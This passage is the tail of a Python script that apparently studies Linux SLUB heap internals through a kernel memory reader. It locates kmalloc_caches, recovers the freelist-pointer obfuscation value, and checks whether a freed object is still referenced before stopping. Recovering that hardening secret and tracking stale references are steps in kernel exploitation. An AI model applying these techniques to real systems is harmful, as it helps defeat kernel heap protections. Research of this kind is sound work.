    L("[T5] (info) if the previous head had been gi(slot %d)=%#x the same"
      " random would be %#018x -> delta %#x"
      % (t1 - 1, gi_prev, alt, alt ^ R))
    out["random"], out["next"] = "%#x" % R, ["%#x" % nxt_last,
                                             "%#x" % nxt_first]
    # cross-check the kmem_cache struct (kallsyms -> kmalloc_caches[][])
    try:
        kbase = syms_kmalloc_caches(kc2)
    except KeyError:
        kbase = None
        L("[T5] kmalloc_caches not in /proc/kallsyms")
    if kbase:
        for k in range(0, 4 * 23):
            cp = k64(kc2.read(kbase + 8 * k, 8), 0)
            if not canon(cp):
                continue
            hdr = kc2.read(cp, 0x100)
            if k32(hdr, 0x18) != 64 or k32(hdr, 0x1C) != 64:
                continue
            blob_c = kc2.read(cp, 0x300)
            name, noff = None, None
            for o in range(0x30, 0x100, 8):
                q = k64(blob_c, o)
                if not canon(q):
                    continue
                try:
                    st = kc2.read(q, 24).split(b"\x00")[0]
                except ValueError:
                    continue
                if st and all(32 <= b < 127 for b in st):
                    name, noff = st.decode(), o
                    break
            where = [o for o in range(0, 0x300, 8) if k64(blob_c, o) == R]
            L("[T5] kmalloc_caches[%d]=%#x size=%d object_size=%d"
              " freelist_off=%#x name@%s=%r ; qword==random at %s"
              % (k, cp, k32(hdr, 0x18), k32(hdr, 0x1C), k32(hdr, 0x20),
                 "-" if noff is None else "+%#x" % noff, name,
                 ["+%#x" % o for o in where] or "none"))
            out.setdefault("caches", []).append(
                dict(k=k, addr="%#x" % cp, size=k32(hdr, 0x18),
                     freelist_off=k32(hdr, 0x20), name=name, name_off=noff,
                     random_at=["%#x" % o for o in where]))
    # G must still be referenced by S: the run is stopped here.
    still = [i for i, s in enumerate(mS) if s["gi"] == G]
    now = [i for i in still if k64(kc2.read(mS[i]["addr"] + 0x10, 8), 0) == G]
    L("[T5] G still referenced by S slots %s (read back: %s) -- stopping here"
      % (still, now))
    out["g_still_referenced_by"] = still
    with open(os.path.join(HERE, "perm_inst1_free.json"), "w") as fh:
        json.dump(out, fh, indent=1)
    return 0


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "layout"
    try:
        if mode == "layout":
            rc = mode_layout(int(sys.argv[2]) if len(sys.argv) > 2 else 42)
        elif mode == "neigh":
            rc = mode_neigh()
        elif mode == "free":
            rc = mode_free()
        else:
            print(__doc__)
            rc = 2
    finally:
        with open(TABLES, "w") as fh:
            fh.write("\n".join(_out) + "\n")
    return rc


if __name__ == "__main__":
    sys.exit(main())
